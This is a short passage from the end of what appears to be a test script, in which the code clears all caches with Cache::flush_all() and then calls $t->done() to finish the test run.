	}
	Cache::flush_all();
}

$t->done();
